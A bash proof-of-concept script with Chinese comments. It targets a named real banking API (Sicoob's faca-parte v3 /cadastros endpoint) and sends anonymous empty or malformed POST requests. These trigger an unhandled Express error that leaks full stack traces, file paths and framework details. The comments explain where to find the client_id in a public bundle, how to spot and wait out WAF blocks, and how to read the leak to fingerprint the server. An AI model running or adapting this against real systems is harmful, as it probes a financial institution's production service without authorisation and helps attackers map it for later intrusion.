#!/usr/bin/env bash
# Sicoob faca-parte v3 /cadastros 匿名拿 Express 完整堆栈（CWE-209）
# 用法: ./sicoob_facaparte_v3_cadastros_stacktrace.sh [client_id]
# 前置: 无需账号/会话/token；client_id 取自 fap-webview Angular bundle 的 environment 对象
# 注意: 本机挂代理时必须 --noproxy '*'，否则会拿到代理错误页造成假 500
set -u
BASE="https://api.sisbr.com.br/sicoob/externo/faca-parte/publico/v3"
CID="${1:-faca-parte-externo}"
CURL="curl -sk --noproxy '*' -m 30"

echo "== [0] 出口预检：client_id 是否有效、IP 是否被 F5 ASM 封 =="
$CURL -o /dev/null -w 'GET /paises -> %{http_code} %{size_download}\n' \
  -H "client_id: $CID" "$BASE/paises"
# 期望 200 / ≈12042B；401/403 → client_id 失效；整站 500 → IP 被封，换节点

echo
echo "== [1] 空体 POST /cadastros：未捕获 TypeError → Express 默认错误页完整堆栈 =="
$CURL -D - -X POST "$BASE/cadastros" \
  -H "client_id: $CID" -H 'Content-Type: application/json' -d '{}' \
  -o /tmp/cadastros_stack.html
echo "---- 响应体关键行 ----"
grep -oE "(TypeError[^<]*|at [^<]*\.js:[0-9]+:[0-9]+|/opt/app-root/src[^<]*)" /tmp/cadastros_stack.html | head -20
# 判据：
#   HTTP/1.1 500
#   Content-Type: text/html; charset=utf-8
#   Content-Length: 2384
#   TypeError: Cannot read properties of undefined (reading 'tipoConta')
#   at /opt/app-root/src/controllers/cadastroController.js:202:35
#   at /opt/app-root/src/services/interceptService.js:38:5 / :20:5
#   at multipart (/opt/app-root/src/node_modules/connect-multiparty/index.js:49:27)

echo
echo "== [1b] 等价触发变体（证明非单一 payload 巧合） =="
# 空 body（Content-Length: 0）
$CURL -o /dev/null -w 'empty body -> %{http_code} %{size_download}\n' \
  -X POST "$BASE/cadastros" -H "client_id: $CID" -H 'Content-Type: application/json' --data-binary ''
# urlencoded body "="
$CURL -o /dev/null -w 'urlencoded "=" -> %{http_code} %{size_download}\n' \
  -X POST "$BASE/cadastros" -H "client_id: $CID" \
  -H 'Content-Type: application/x-www-form-urlencoded' --data '='

echo
echo "== [1c] 鉴权层对照：不带 client_id 头 =="
$CURL -o /dev/null -w 'POST /cadastros (no client_id) -> %{http_code} %{size_download}\n' \
  -X POST "$BASE/cadastros" -H 'Content-Type: application/json' -d '{}'
# 期望 401 → 证明存在 client_id 身份层

echo
echo "== [2] 证否：真实结构 POST 只拿到业务化 97B，进不了控制器后续分支 =="
$CURL -w '\n[%{http_code} %{size_download}]\n' -X POST "$BASE/cadastros" \
  -H "client_id: $CID" -H 'Content-Type: application/json' \
  -d '{"cadastroInicial":{"cpf":"<合法校验位CPF>","tipoConta":"PF"},"endereco":{},"device":{},"passo":0,"situacao":"INCOMPLETO"}'
# 期望 500 / 97B {"httpCode":"500","httpMessage":"Internal Server Error","moreInformation":"Invalid request type"}
# multipart 同字段亦为 97B → 网关要求 multipart 而控制器读 JSON 结构，两口径互斥

echo
echo "== 解读 =="
# - /opt/app-root/src → OpenShift S2I nodejs builder
# - cadastroController.js / interceptService.js + 行号 → 业务分层
# - connect-multiparty:49 → 上传面用 multiparty
# - 泄露不可升级为权限/数据/写入面（见知识库 usage 第 4 节）
# 失败排查：
#   - 只回 170B {"mensagens":[{"mensagem":"A URL requisitada foi rejeitada..."}]} → 已被 F5 ASM 全路径封禁，
#     等 ~60s 自恢复；换出口 IP 无效（封禁键不随源 IP 变化）
#   - 只回通用 JSON 500 / WAF 403 页，而无 <pre>+TypeError → 已补错误处理器
#   - 本机代理 HTML → 代理页，不是目标堆栈，加 --noproxy '*'
#   - 完整合法字段 → 200/201，仅说明缺字段引异常，堆栈需用空体/畸形体复现